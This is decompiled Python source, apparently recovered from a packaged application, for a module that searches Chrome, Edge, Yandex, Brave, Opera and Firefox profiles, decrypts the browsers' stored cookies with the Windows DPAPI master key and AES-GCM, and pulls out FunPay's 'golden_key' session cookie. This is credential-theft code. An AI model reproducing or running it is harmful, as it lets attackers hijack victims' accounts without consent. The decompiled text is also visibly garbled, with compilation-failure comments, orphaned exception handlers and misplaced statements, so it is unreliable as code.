# Decompiled with PyLingual (https://pylingual.io)
# Internal filename: 'app/services/cookie_extractor.py'
# Bytecode version: 3.12.0rc2 (3531)
# Source timestamp: 1970-01-01 00:00:00 UTC (0)

import base64
import ctypes
import glob
import json
import os
import shutil
import sqlite3
import tempfile
from ctypes import wintypes
from typing import Any, Dict, Optional
from cryptography.hazmat.primitives.ciphers.aead import AESGCM
class DATA_BLOB(ctypes.Structure):
    _fields_ = [('cbData', wintypes.DWORD), ('pbData', ctypes.POINTER(ctypes.c_char))]
def _win32_decrypt_dpapi(encrypted_bytes: bytes) -> bytes:
    # irreducible cflow, using cdg fallback
    # ***<module>._win32_decrypt_dpapi: Failure: Compilation Error
    if os.name != 'nt':
        return b''
    pDataIn = DATA_BLOB(len(encrypted_bytes), ctypes.cast(ctypes.create_string_buffer(encrypted_bytes), ctypes.POINTER(ctypes.c_char)))
    pDataOut = DATA_BLOB()
    if ctypes.windll.crypt32.CryptUnprotectData(ctypes.byref(pDataIn), None, None, None, None, 0, ctypes.byref(pDataOut)):
        result = ctypes.string_at(pDataOut.pbData, pDataOut.cbData)
        ctypes.windll.kernel32.LocalFree(pDataOut.pbData)
        return result
        return b''
            except Exception:
                    return b''
def _get_chromium_master_key(local_state_path: str) -> bytes:
    if not os.path.exists(local_state_path):
        return b''
    else:
        try:
            with open(local_state_path, 'r', encoding='utf-8') as f:
                local_state = json.load(f)
            encrypted_key = base64.b64decode(local_state['os_crypt']['encrypted_key'])
            if encrypted_key.startswith(b'DPAPI'):
                encrypted_key = encrypted_key[5:]
            return _win32_decrypt_dpapi(encrypted_key)
        except Exception:
            return b''
def _decrypt_chromium_cookie(encrypted_value: bytes, master_key: bytes) -> str:
    try:
        if encrypted_value.startswith(b'v10') or encrypted_value.startswith(b'v11'):
            nonce = encrypted_value[3:15]
            ciphertext = encrypted_value[15:]
            aesgcm = AESGCM(master_key)
            decrypted = aesgcm.decrypt(nonce, ciphertext, None)
            return decrypted.decode('utf-8')
        else:
            return _win32_decrypt_dpapi(encrypted_value).decode('utf-8')
    except Exception:
        return ''
def _scan_chromium_profiles(user_data_path: str, browser_name: str) -> Optional[Dict[str, Any]]:
    # irreducible cflow, using cdg fallback
    # ***<module>._scan_chromium_profiles: Failure: Compilation Error
    if not os.path.exists(user_data_path):
        return
    else:
        local_state_path = os.path.join(user_data_path, 'Local State')
        master_key = _get_chromium_master_key(local_state_path)
        profile_dirs = ['Default', 'Profile 1', 'Profile 2', 'Profile 3', 'Profile 4', 'Profile 5', 'Guest Profile', 'System Profile']
        try:
            found_dirs = glob.glob(os.path.join(user_data_path, 'Profile *'))
            for fd in found_dirs:
                basename = os.path.basename(fd)
                if basename not in profile_dirs:
                    profile_dirs.append(basename)
        except Exception:
            pass
        for profile in profile_dirs:
            pass
    cookie_paths = [os.path.join(user_data_path, profile, 'Network', 'Cookies'), os.path.join(user_data_path, profile, 'Cookies')]
    for cookie_path in cookie_paths:
        pass
    if not os.path.exists(cookie_path):
        continue
    else:
        temp_db = tempfile.NamedTemporaryFile(delete=False, suffix='.sqlite').name
    shutil.copy2(cookie_path, temp_db)
    conn = sqlite3.connect(temp_db)
    cursor = conn.cursor()
    cursor.execute('SELECT name, value, encrypted_value FROM cookies WHERE host_key LIKE \'%funpay.com%\' AND name = \'golden_key\'')
    rows = cursor.fetchall()
    conn.close()
    for name, value, enc_val in rows:
        pass
    if value and len(value) >= 32:
        pass
    return {'golden_key': value, 'browser': f'{browser_name} ({profile})'}
        try:
            os.remove(temp_db)
        except Exception:
            pass
        else:
            pass
    if enc_val and master_key:
        pass
    decrypted = _decrypt_chromium_cookie(enc_val, master_key)
    if decrypted and len(decrypted) >= 32:
        pass
    return {'golden_key': decrypted, 'browser': f'{browser_name} ({profile})'}
        try:
            pass
        except Exception:
            pass
        else:
            pass
    if os.path.exists(temp_db):
        try:
            os.remove(temp_db)
            pass
    except Exception:
        pass
    pass
        try:
            pass
def _scan_firefox() -> Optional[Dict[str, Any]]:
    # irreducible cflow, using cdg fallback
    # ***<module>._scan_firefox: Failure: Compilation Error
    app_data = os.environ.get('APPDATA', '')
    firefox_profiles = os.path.join(app_data, 'Mozilla', 'Firefox', 'Profiles')
    if not os.path.exists(firefox_profiles):
        return
    db_paths = glob.glob(os.path.join(firefox_profiles, '*', 'cookies.sqlite'))
    for db_path in db_paths:
            temp_db = tempfile.NamedTemporaryFile(delete=False, suffix='.sqlite').name
                shutil.copy2(db_path, temp_db)
                conn = sqlite3.connect(temp_db)
                cursor = conn.cursor()
                cursor.execute('SELECT name, value FROM moz_cookies WHERE host LIKE \'%funpay.com%\' AND name = \'golden_key\'')
                rows = cursor.fetchall()
                conn.close()
                for name, value in rows:
                        if value and len(value) >= 32:
                                profile_name = os.path.basename(os.path.dirname(db_path))
                                return {'golden_key': value, 'browser': f'Mozilla Firefox ({profile_name})'}
                                    if os.path.exists(temp_db):
                                        os.remove(temp_db)
                                    pass
                                    try:
                                        pass
                                    except Exception:
                                        pass
                                    else:
                                        pass
                return None
                                            except Exception:
                                                    return
                            except Exception:
                                    pass
                                    try:
                                        pass
def extract_funpay_golden_key() -> Optional[Dict[str, Any]]:
    # ***<module>.extract_funpay_golden_key: Failure: Different bytecode
    local_app_data = os.environ.get('LOCALAPPDATA', '')
    app_data = os.environ.get('APPDATA', '')
    chromium_browsers = [('Google Chrome', os.path.join(local_app_data, 'Google', 'Chrome', 'User Data')), ('Microsoft Edge', os.path.join(local_app_data, 'Microsoft', 'Edge', 'User Data')), ('Yandex Browser', os.path.join(local_app_data, 'Yandex', 'YandexBrowser', 'User Data')), ('Brave Browser', os.path.join(local_app_data, 'BraveSoftware', 'Brave-Browser', 'User Data')), ('Opera', os.path.join(app_data, 'Opera Software', 'Opera Stable')), ('Opera GX', os.path.join(local_app_data, 'Vivaldi', 'User Data')), ('Chromium', os.path.join(local_app_data, 'Chromium', 'User Data'))]
    for browser_name, user_data_path in chromium_browsers:
        result = _scan_chromium_profiles(user_data_path, browser_name)
        if result:
            return result
    ff_result = _scan_firefox()
    if ff_result:
        return ff_result